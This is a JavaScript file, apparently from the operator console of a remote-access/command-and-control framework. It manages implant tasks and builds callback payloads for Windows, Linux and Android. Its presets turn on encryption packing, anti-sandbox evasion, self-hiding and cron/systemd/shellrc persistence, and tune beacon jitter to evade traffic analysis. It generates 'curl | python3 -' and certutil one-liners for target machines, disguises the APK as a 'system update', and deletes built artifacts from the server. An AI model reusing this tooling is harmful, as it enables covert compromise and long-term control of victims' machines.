// 倚天剑控制台 · 任务/构建/摘要/主机组合框（自 console.js 拆分，1.1.1）
/* ------------------------------------------------------------ 任务 -- */
const STATUS_TXT = {0: "待下发", 1: "已发送", 2: "完成", 3: "失败"};

async function loadTasks() {
  const box = $("tk-body");
  const all = $("tk-all").checked;
  try {
    const q = all ? "" : (S.cur ? "?session=" + encodeURIComponent(S.cur) : "");
    const j = await api("/api/tasks" + q);
    const list = j.tasks || [];
    $("tk-info").textContent = list.length + " 条";
    if (!list.length) { box.innerHTML = '<div class="empty">暂无任务</div>'; return; }
    box.innerHTML = '<table><thead><tr><th style="width:56px" title="任务序号：服务端自增主键，仅用于区分与轮询，与截屏内容无关">序号</th>' +
      '<th style="width:auto">命令</th>' +
      '<th style="width:92px">会话</th>' +
      "<th style='width:70px'>状态</th>" +
      // 152px：19 字符时间戳 + 左右各 10px padding 约需 150px，给 130px 会被裁掉分秒
      "<th style='width:152px'>时间</th></tr></thead><tbody>" +
      list.map(t => {
        const st = Number(t.status) || 0;
        const cls = st === 2 ? "ok" : (st === 3 ? "bad" : "warn");
        return '<tr data-tid="' + t.id + '">' +
          '<td class="dim">' + t.id + "</td>" +
          "<td>" + esc(t.cmd) + "</td>" +
          '<td class="dim">' + esc((t.session_id || "").slice(0, 8)) + "</td>" +
          '<td class="' + cls + '">' + (STATUS_TXT[st] || st) + "</td>" +
          '<td class="dim">' + fmtTime(t.created) + "</td></tr>";
      }).join("") +
      "</tbody></table>";
    box.querySelectorAll("tr[data-tid]").forEach(el => {
      el.onclick = () => {
        box.querySelectorAll("tr").forEach(r => r.classList.remove("sel"));
        el.classList.add("sel");
        showTask(Number(el.dataset.tid));
      };
    });
  } catch (e) {
    box.innerHTML = '<div class="empty bad">' + esc(e.message) + "</div>";
  }
}

async function showTask(tid) {
  const out = $("tk-out");
  // 首次点任务时把输出区展开（见 #p-tasks.no-sel 的注释）
  const pane = $("p-tasks");
  if (pane) pane.classList.remove("no-sel");
  out.textContent = "读取 #" + tid + " …";
  try {
    const t = await api("/api/task/" + tid);
    let txt = t.output || "";
    if (t.output_b64) txt = "[二进制输出 " + txt.length + " 字符 base64]";
    out.textContent = "#" + tid + "  " + t.cmd + "  status=" + t.status +
      "\nargs: " + JSON.stringify(t.args || {}) + "\n\n" + (txt || "（无输出）");
  } catch (e) {
    out.textContent = "失败: " + e.message;
  }
}

/* ------------------------------------------------------------ 构建 --
 * 默认路径零配置。三个场景预设固定住常用组合，高级选项收进 <details>。
 */
const PRESETS = {
  // 两个 C# 预设的加壳/隐藏/持久化/对抗配置完全相同，差异只有连接模式
  // （session 长连接 vs beacon 轮询）与 sleep 间隔。
  quick:   {lang: "cs",  pack: true,  autopersist: true,  autohide: true,
            evasion: true, evasionStrict: false,
            mode: "session", tr: "tcp", sleep: 5,  jitter: 20,
            hint: "C# 原生 exe + 加密壳。长连接常驻，命令秒级回显，" +
                  "适合自己盯着操作。隐藏/持久化/对抗链同样是上线即自动执行。"},
  // 免杀优先：beacon + http，无常驻 socket，网络侧只见周期性 HTTPS 轮询；
  // sleep=90 + jitter=40 使间隔落在 54~126 秒随机，打散周期性 beaconing 特征；
  // evasionStrict 开严格对抗链，启动略慢、体积略增。代价是每条命令最多等一个周期。
  stealth: {lang: "cs",  pack: true,  autopersist: true,  autohide: true,
            evasion: true, evasionStrict: true,
            mode: "beacon", tr: "http", sleep: 90, jitter: 40,
            hint: "C# + 加密壳。90 秒轮询（±40% 抖动）走 HTTP，无常驻连接、" +
                  "外连无固定周期，抗流量分析最强。代价：命令最多等 90 秒才回。"},
  // Linux 轨：单 .py，目标机只需 python3。产物是脚本，一行命令走 curl | python3 -。
  linux:   {lang: "linux", pack: false, autopersist: true, autohide: true,
            evasion: false, evasionStrict: false,
            mode: "session", tr: "tcp", sleep: 5,  jitter: 20,
            hint: "Linux 单文件 .py，需 python3。生成后直接给出 " +
                  "curl -fsSL <链接> | python3 - 一行命令；落地即自隐藏到 " +
                  "~/.cache/fontconfig/ 并按 cron→systemd→shellrc 择优自启。"},
  mobile:  {lang: "apk", pack: false, autopersist: false, autohide: false,
            evasion: false, evasionStrict: false,
            mode: "session", tr: "tcp", sleep: 5,  jitter: 20,
            hint: "Android APK，需 Android 5.0+，装完要手动给权限。"},
};

function applyPreset(key) {
  S.preset = key;
  const p = PRESETS[key];
  document.querySelectorAll("#presets button").forEach(b => {
    b.classList.toggle("on", b.dataset.preset === key);
  });
  $("b-lang").value = p.lang;
  $("b-pack").checked = p.pack;
  $("b-autopersist").checked = p.autopersist;
  $("b-autohide").checked = p.autohide;
  $("b-evasion").checked = !!p.evasion;
  $("b-evasion-strict").checked = !!p.evasionStrict;
  $("b-mode").value = p.mode;
  $("b-tr").value = p.tr;
  $("b-sleep").value = p.sleep;
  $("b-jitter").value = p.jitter;
  syncLangFields();
  updateNameHint();
  // JS 赋值改控件不触发 change，摘要必须在这里显式重算
  renderSummary();
  scheduleFixedOneliner();
}

/* 语言相关字段的显隐：预设切换和手动切换都要走这里 */
function syncLangFields() {
  const v = $("b-lang").value;
  const tr = $("b-tr").value;
  // DNS 域只在 dns 传输下有意义；C# 轨不支持 dns，下面会把它改回 tcp
  $("b-dnsbox").style.display = (tr === "dns") ? "block" : "none";
  $("b-apk").style.display = (v === "apk") ? "block" : "none";
  // 驻留/加壳/对抗对 C# 与 Linux 都适用，只有 APK 不适用
  $("b-resident").style.display = (v === "apk") ? "none" : "block";
  // C# 轨不支持 DNS 传输，选到 dns 时给个明确提示而不是等构建失败
  if (v === "cs" && tr === "dns") {
    $("b-tr").value = "tcp";
    $("b-dnsbox").style.display = "none";
  }
}

/* 文件名提示：显示最终落地的完整文件名 */
function updateNameHint() {
  const lang = $("b-lang").value;
  const n = ($("b-name").value || "yj_01").trim();
  // Linux 轨产出 .py，其余 .exe / .apk
  const ext = lang === "apk" ? ".apk" : (lang === "linux" ? ".py" : ".exe");
  $("name-hint").textContent = "产出: " + n + ext;
  renderSummary();
}

/* 配置摘要。构建参数散在 6 个下拉框、4 个输入框、5 个复选框里，
   点生成前逐个回头核对不现实。这里摊开最终生效值。
   回连地址与端口用黄铜色：填错这两项载荷永远不上线。 */
function renderSummary() {
  const el = $("b-sum");
  if (!el) return;
  const lang = $("b-lang").value;
  const mode = $("b-mode").value;
  const tr = $("b-tr").value;
  const host = $("b-host").value;
  const port = $("b-port").value;
  const pack = $("b-pack").checked;
  const ap = $("b-autopersist").checked;
  const ah = $("b-autohide").checked;
  const ev = $("b-evasion").checked;
  const langName = {cs: "C# exe", linux: "Linux .py", sh: "Linux .py",
                    elf: "Linux .py", apk: "Android APK"}[lang] || lang;
  const rows = [
    ["回连", "<i>" + esc(host) + ":" + esc(port) + "</i> · " + esc(tr)],
    ["形态", esc(langName) + (pack ? " · 加壳" : " · 裸")],
    ["模式", esc(mode) + (mode === "beacon"
        ? " · " + esc($("b-sleep").value) + "s ±" + esc($("b-jitter").value) + "%"
        : " · 长连接")],
    ["驻留", lang === "apk" ? "不适用"
        : (ap ? "开 · " + esc($("b-pm").value) : "<em>关</em>")
          + (ah ? " · 自隐藏" : "")],
    ["对抗", lang === "apk" ? "不适用"
        : (ev ? "反沙箱门禁" + ($("b-evasion-strict").checked ? " · 长休眠" : "")
              : "<em>关</em>")],
  ];
  el.innerHTML = rows.map(r =>
    '<span class="sk">' + r[0] + '</span><span class="sv">' + r[1] + "</span>"
  ).join("");
}

/* 回连地址候选：从 /api/env 拉本机所有 IPv4，连同服务端默认域名一起
 * 喂给自绘下拉，并同步服务端真实端口。
 *
 * 这里只准备「候选」，绝不覆盖输入框里的值。上一版是无条件
 * sel.value = lan，把默认域名和操作员手填的内容全冲掉了——
 * 而且它是个 <select>，物理上就填不进域名。
 */
function hostOptions() {
  const j = S.env || {};
  const out = [];
  const seen = {};
  const push = (v, note) => {
    if (!v || seen[v]) return;
    seen[v] = 1;
    out.push({ v: v, note: note || "" });
  };
  if (j.default_host) push(j.default_host, "默认");
  (j.ips || []).forEach(ip => push(
    ip, ip.startsWith("127.") ? "本机测试" : "本机网卡"));
  return out;
}

/* 自绘下拉。input 里照样随便打字，点右侧箭头才开面板。
 * 面板位置、配色、行高都跟 select 一套，不再弹系统白底列表。
 *
 * 面板挂在 document.body 上，用 getBoundingClientRect() 算 fixed 坐标。
 * 塞在 .cbox 里面会被 .sbody 的 overflow-y:auto 裁掉——回连地址就在
 * 那个容器里，输入框靠下时候选列表直接被底边切一半。
 *
 * 全局监听器只装一次：所有组合框共用一个 active，谁开谁登记，
 * 关闭时清空。这样重复调用 bindCombo 也不会堆监听器。
 */
let _comboActive = null;

document.addEventListener("mousedown", ev => {
  const a = _comboActive;
  if (!a) return;
  // 点面板内部（选项自己处理）、点输入框、点箭头按钮，都不算"点外面"。
  // 点输入框也要收起——以前点它不关，面板一直挡着下面的内容。
  if (a.pop.contains(ev.target)) return;
  if (a.box.contains(ev.target)) { a.close(); return; }
  a.close();
}, true);

// 窗口尺寸变了或页面滚了，fixed 坐标就失效了，直接收起，别让面板飘在错位处
window.addEventListener("resize", () => { if (_comboActive) _comboActive.close(); });
window.addEventListener("scroll", () => { if (_comboActive) _comboActive.close(); }, true);

function bindCombo(boxId, inputId) {
  const box = $(boxId);
  const inp = $(inputId);
  if (!box || !inp) return;
  const btn = box.querySelector(".cbox-btn");
  if (!btn) return;
  // 已经绑过就别再绑一遍，否则 btn.onclick 被覆盖、input 监听器叠加
  if (box.dataset.comboBound) return;
  box.dataset.comboBound = "1";

  const close = () => {
    if (box._pop) {
      box._pop.remove();
      box._pop = null;
    }
    box.classList.remove("on");
    btn.setAttribute("aria-expanded", "false");
    if (_comboActive && _comboActive.box === box) _comboActive = null;
  };

  /* 面板定位：默认向下弹；下方空间不够就向上弹。
     宽度跟着输入框，左右夹在视口内，避免靠右的投递面板溢出。 */
  const place = (pop) => {
    const r = inp.getBoundingClientRect();
    const vw = window.innerWidth, vh = window.innerHeight;
    const w = r.width;
    let left = r.left;
    if (left + w > vw - 8) left = Math.max(8, vw - 8 - w);
    pop.style.width = w + "px";
    pop.style.left = left + "px";

    // 先贴到下方量高度，再决定要不要翻上去
    pop.style.top = (r.bottom + 4) + "px";
    pop.classList.remove("up");
    const ph = pop.offsetHeight;
    if (r.bottom + 4 + ph > vh - 8 && r.top - 4 - ph >= 8) {
      pop.style.top = (r.top - 4 - ph) + "px";
      pop.classList.add("up");
    }
  };

  const open = () => {
    close();
    const opts = hostOptions();
    const pop = document.createElement("div");
    pop.className = "cbox-pop";
    const cur = inp.value.trim();
    if (!opts.length) {
      pop.innerHTML = '<div class="cbox-opt" style="cursor:default">' +
        "没有候选，直接输入域名或 IP</div>";
    } else {
      pop.innerHTML = opts.map(o =>
        '<div class="cbox-opt' + (o.v === cur ? " on" : "") + '" data-v="' +
        esc(o.v) + '"><b>' + esc(o.v) + "</b>" +
        (o.note ? "<span>" + esc(o.note) + "</span>" : "") + "</div>"
      ).join("");
    }
    document.body.appendChild(pop);
    box._pop = pop;
    box.classList.add("on");
    btn.setAttribute("aria-expanded", "true");
    place(pop);
    _comboActive = { box: box, pop: pop, close: close };

    pop.querySelectorAll(".cbox-opt[data-v]").forEach(el => {
      el.onmousedown = ev => {
        ev.preventDefault();          // 别让输入框先失焦
        inp.value = el.dataset.v;
        close();
        // 走一遍 onchange/oninput，摘要才会跟着更新
        inp.dispatchEvent(new Event("input", { bubbles: true }));
        inp.dispatchEvent(new Event("change", { bubbles: true }));
        inp.focus();
      };
    });
  };

  btn.onclick = ev => {
    ev.stopPropagation();
    if (box._pop) close(); else open();
  };

  inp.addEventListener("keydown", ev => {
    if (ev.key === "Escape") { close(); return; }
    // 下箭头开面板，键盘也能用；已开时交给面板内的方向键
    if (ev.key === "ArrowDown" && !box._pop) {
      ev.preventDefault();
      open();
      const first = box._pop && box._pop.querySelector(".cbox-opt[data-v]");
      if (first) first.classList.add("hl");
    }
  });
  // 输入框内容变了就收起面板，避免候选和实际值对不上
  inp.addEventListener("input", () => close());
}

async function loadHosts() {
  const inp = $("b-host");
  const inp2 = $("dv-host");
  try {
    const j = await api("/api/env");
    S.env = j;                       // 候选从这里取，见 hostOptions()

    // 只在输入框为空时补默认值，已经有内容就不动
    if (inp && !inp.value.trim() && j.default_host) inp.value = j.default_host;
    if (inp2 && !inp2.value.trim() && j.default_host) inp2.value = j.default_host;

    // 端口必须与服务端实际监听一致。硬编码 8443 而服务器在 18443 时，
    // 载荷连的是空端口，握手被拒，服务端不会有任何连接日志。
    if (j.default_port) {
      $("b-port").value = j.default_port;
      const dp = $("dv-port");
      if (dp) dp.value = j.default_port;
    }
    // 三个传输各自的实际监听端口，供 doBuild() 做错配拦截
    S.envPorts = j.ports || null;
    // 载荷体积跟着 env 一起回来，这里刷一遍页面上所有占位
    refreshSizeLabels();

    const cur = (inp && inp.value.trim()) || "";
    $("host-hint").textContent = cur
      ? "当前回连 " + cur + "，端口 " + (j.default_port || "") +
        " 取自服务端实际监听值。载荷在本机跑就填 127.0.0.1。"
      : "只找到回环地址，目标机在别的机器上时需要手动填可达 IP 或域名。";
    // 回连地址与端口在这里才填进控件，摘要必须之后重算
    renderSummary();
  } catch (e) {
    S.env = null;
  }
}

/* 只重取体积，不碰任何输入框。
 *
 * 构建成功后调用。不能直接复用 loadHosts()：那个函数会把回连地址和
 * 端口输入框重置成服务端默认值，构建完一次就把操作员手填的内容冲掉。
 */
async function reloadSizes() {
  try {
    const j = await api("/api/env");
    S.env = j;
    refreshSizeLabels();
  } catch (e) {
    // 取不到就维持现状，页面上还是上一轮的数字，不影响构建本身
  }
}

function buildFormBody() {
  const lang = $("b-lang").value;
  const port = parseInt($("b-port").value || "18443");
  const tr = $("b-tr").value;
  const body = {
    name: ($("b-name").value || "yj_01").trim(),
    host: $("b-host").value,
    port: port,
    transport: tr,
    mode: $("b-mode").value,
    sleep: parseInt($("b-sleep").value || "5"),
    jitter: parseInt($("b-jitter").value || "20"),
    lang: lang,
  };
  if (lang === "apk") {
    Object.assign(body, {
      pkg: $("b-pkg").value || "com.android.systemupdate",
      label: $("b-label").value || "系统更新",
    });
  } else if (lang === "linux") {
    // Linux 轨产出单 .py（内嵌 lzma zipapp + 自落盘 stub）。
    // 缺这个分支时，界面的持久化 / 自隐藏三项对 Linux 完全不生效。
    Object.assign(body, {
      dns_domain: $("b-dns").value,
      persist_method: $("b-pm").value,
      autopersist: $("b-autopersist").checked,
      autohide: $("b-autohide").checked,
    });
  } else if (lang === "cs") {
    // C# 同样支持加壳 / 自动隐藏 / 自动持久化：
    //   pack=true 走 .NET 加密壳（cs_packer.py）；
    //   autohide / autopersist 由 Cfg 编译期常量驱动 BootstrapResidency()。
    Object.assign(body, {
      pack: $("b-pack").checked,
      persist_method: $("b-pm").value,
      autopersist: $("b-autopersist").checked,
      autohide: $("b-autohide").checked,
      evasion: $("b-evasion").checked,
      evasion_strict: $("b-evasion-strict").checked,
      // 上线即自动跑完整条对抗链，界面无开关
      auto_ops: true,
      auto_ops_level: "full",
    });
  }
  const hint = {cs: "生成中（csc 编译约 3~8 秒）…",
                linux: "生成中（打包 zipapp 约 1~2 秒）…",
                apk: "生成中（javac + d8 + aapt2 约 10~30 秒）…"};
  return {lang: lang, port: port, tr: tr, body: body, hint: hint};
}

function confirmPortMatch(req) {
  // 端口错配时构建与运行都正常，但载荷连的是没人监听的端口，握手被 RST，
  // 服务端不会有任何连接日志，而界面指标全都正常。不阻断：可能确实要连另一台服务端。
  if (!S.envPorts) return true;
  const want = S.envPorts[req.tr];
  if (want && req.port !== want) {
    const msg = "端口 " + req.port + " 与本服务端 " + req.tr + " 传输实际监听的 " +
                want + " 不一致。这样生成的载荷会连不上，" +
                "服务端不会留下任何连接日志。确定继续？";
    if (!confirm(msg)) {
      $("b-port").value = want;
      toast("已把端口改回 " + want);
      return false;
    }
  }
  return true;
}

function oneLinerHtml(j) {
  if (!j.oneliner) return "";
  const validity = j.share_ttl ? Math.round(j.share_ttl / 60) + " 分钟内有效" : "长期有效、不过期";
  const times = j.share_uses ? "最多 " + j.share_uses + " 次" : "不限使用次数";
  return '<div style="margin-top:8px;padding:8px;border:1px solid var(--line);' +
    'border-radius:6px;background:var(--bg2)">' +
      '<div class="dim" style="font-size:11.5px;margin-bottom:4px">' +
        "目标机一行命令（执行时服务端现构建，成功后自动删产物 · " +
        validity + " · " + times + "）</div>" +
      '<code id="b-ol" style="display:block;word-break:break-all;' +
      'font-size:11.5px;line-height:1.5">' + esc(j.oneliner) + "</code>" +
      '<div style="margin-top:6px;display:flex;gap:6px;flex-wrap:wrap">' +
        '<button class="sm primary" id="b-olcopy">复制一行命令</button>' +
        (j.oneliner_save
          ? '<button class="sm" id="b-olsave" title="' +
            esc(j.oneliner_save) + '">复制落盘版</button>' : "") +
        (j.oneliner_certutil
          ? '<button class="sm" id="b-olcert" title="' +
            esc(j.oneliner_certutil) + '">复制 certutil 备用</button>' : "") +
      "</div>" +
      (j.note ? '<div class="dim" style="font-size:11px;margin-top:5px">' +
                esc(j.note) + "</div>" : "") +
    "</div>";
}

function bindOneLinerCopy(j) {
  const cp = (txt, el) => {
    navigator.clipboard.writeText(txt).then(
      () => { el.textContent = "已复制"; },
      () => { el.textContent = "复制失败，手动选中"; });
  };
  [["b-olcopy", j.oneliner], ["b-olsave", j.oneliner_save],
   ["b-olcert", j.oneliner_certutil]].forEach(pair => {
    const el = $(pair[0]);
    if (el && pair[1]) el.onclick = () => cp(pair[1], el);
  });
}

let _fixedOlSeq = 0, _fixedOlTimer = null, _fixedOlData = null;

function renderFixedOneliner(j) {
  const box = $("b-fixed-oneliner");
  if (!box) return;
  _fixedOlData = j;
  box.innerHTML =
    '<div class="fo-hd">目标机一行命令 <span>长期有效 · 不限次数</span></div>' +
    '<code id="b-fixed-code">' + esc(j.oneliner || "") + "</code>" +
    '<div class="fo-actions">' +
      '<button class="sm primary" id="b-fixed-copy">复制一行命令</button>' +
      (j.oneliner_save ? '<button class="sm" id="b-fixed-save">复制落盘版</button>' : "") +
      (j.oneliner_certutil ? '<button class="sm" id="b-fixed-cert">certutil 备用</button>' : "") +
    "</div>";
  const cp = (txt, el) => {
    navigator.clipboard.writeText(txt).then(
      () => { el.textContent = "已复制"; },
      () => { el.textContent = "复制失败，手动选中"; });
  };
  [["b-fixed-copy", j.oneliner], ["b-fixed-save", j.oneliner_save],
   ["b-fixed-cert", j.oneliner_certutil]].forEach(pair => {
    const el = $(pair[0]);
    if (el && pair[1]) el.onclick = () => cp(pair[1], el);
  });
}

async function refreshFixedOneliner() {
  const box = $("b-fixed-oneliner");
  if (!box || !S.token) return;
  const seq = ++_fixedOlSeq;
  if (!_fixedOlData) {
    box.innerHTML = '<div class="fo-hd">目标机一行命令</div>' +
      '<div class="dim" style="font-size:11px">正在生成固定命令…</div>';
  }
  try {
    const j = await api("/api/bootstrap", {method: "POST", body: buildFormBody().body});
    if (seq !== _fixedOlSeq) return;
    renderFixedOneliner(j);
  } catch (e) {
    if (seq !== _fixedOlSeq) return;
    box.innerHTML = '<div class="fo-hd">目标机一行命令</div>' +
      '<div class="fo-err">生成失败: ' + esc(e.message) + "</div>";
  }
}

function scheduleFixedOneliner(delay) {
  clearTimeout(_fixedOlTimer);
  _fixedOlTimer = setTimeout(refreshFixedOneliner, delay || 350);
}

async function doBuild() {
  const req = buildFormBody();
  const lang = req.lang, body = req.body, hint = req.hint;
  if (!confirmPortMatch(req)) return;
  const btn = $("build");
  btn.disabled = true;
  btn.textContent = "生成中…";
  $("build-out").textContent = hint[lang] || "生成中…";
  try {
    const j = await api("/api/builds", {method: "POST", body: body});
    const name = (j.path || "").split(/[\\/]/).pop();
    // 加壳状态必须显式回显：加壳失败时不能静默给出明文 exe
    let packLine = "";
    if (j.packed) {
      packLine = '<div class="ok">✓ 已加壳 · ' + fmtSize(j.pack_plain_size) +
                 ' → ' + fmtSize(j.size) + '（' + j.pack_ratio + '%）</div>';
    } else if (j.pack_error) {
      packLine = '<div class="bad">✗ 加壳失败（已回退为明文 exe）: ' +
                 esc(j.pack_error).slice(0, 300) + "</div>";
    }
    let autoLine = "";
    if (body.autohide || body.autopersist) {
      const parts = [];
      if (body.autohide) parts.push("自动隐藏");
      if (body.autopersist) parts.push("自动持久化(" + (body.persist_method || "auto") + ")");
      autoLine = '<div class="dim" style="font-size:11.5px">运行后自动执行: ' +
                 parts.join(" + ") + "，无需下发命令</div>";
    }
    // F11：一行命令现在指向 /b/<token>（目标机触发现构建）；直接下载按钮
    // 仍拿本次已构建产物，两条路径互不影响。
    const olLine = oneLinerHtml(j);
    $("build-out").innerHTML =
      '<div class="okline">✓ 已生成</div>' +
      "<div>" + esc(name) + " · " + fmtSize(j.size) + "</div>" +
      packLine + autoLine + olLine +
      '<div style="margin-top:6px;display:flex;gap:6px">' +
        '<button class="sm primary" id="b-dl">下载到本机</button>' +
        '<button class="sm" id="b-again">再生成一个</button>' +
      "</div>";
    bindOneLinerCopy(j);
    // 刚构建完，sizes.json 已经更新，把页面上的体积标签刷一遍。
    // 这里单独发一次 env 而不是复用 loadHosts()：后者会顺手把端口
    // 输入框重置成默认值，构建完一次就把操作员手填的端口冲掉。
    reloadSizes();

    // 自动下载并删除服务器副本。先 await 拿到字节，再让服务端删（grace=0）。
    // 删的是磁盘副本，不影响 build 记录：植入体回连校验 server_pub + build_token，
    // 与文件无关，所以服务器不留产物不会让载荷连不上。
    const autoDl = $("b-autodl").checked;
    const dlBtn = $("b-dl");
    if (autoDl) {
      const url = "/api/payloads/" + encodeURIComponent(name);
      dlBtn.textContent = "下载中…";
      dlBtn.disabled = true;
      // 不 await，避免阻塞后面的按钮绑定
      dl(url, {deleteAfter: true}).then(ok => {
        dlBtn.disabled = false;
        if (ok) {
          // 副本已删，再点只会 404，改成终态
          dlBtn.textContent = "已下载 · 服务器副本已删除";
          dlBtn.disabled = true;
          dlBtn.title = "产物已下载到本机，服务器上不再保留";
        } else {
          // 下载失败时服务器副本必须留着。deleteAfter 只在成功分支触发。
          dlBtn.textContent = "重试下载";
          dlBtn.title = "上次下载失败，服务器副本仍在";
          dlBtn.onclick = () => dl(url, {deleteAfter: true})
            .catch(e => toast("下载失败：" + e.message, true));
        }
      });
    } else {
      dlBtn.onclick = () => dl("/api/payloads/" + encodeURIComponent(name))
        .catch(e => toast("下载失败：" + e.message, true));
    }
    $("b-again").onclick = () => {
      // 递增编号，避免连续生成同名文件互相覆盖
      const base = ($("b-name").value || "yj_01").replace(/_\d+$/, "");
      const m = ($("b-name").value || "").match(/_(\d+)$/);
      const n = m ? String(parseInt(m[1]) + 1).padStart(2, "0") : "02";
      $("b-name").value = base + "_" + n;
      updateNameHint();
      $("build-out").innerHTML = "";
      doBuild();
    };
    loadPayloads();
  } catch (e) {
    $("build-out").innerHTML = '<div class="bad">失败: ' + esc(e.message) + "</div>";
  } finally {
    btn.disabled = false;
    btn.textContent = "生成";
  }
}
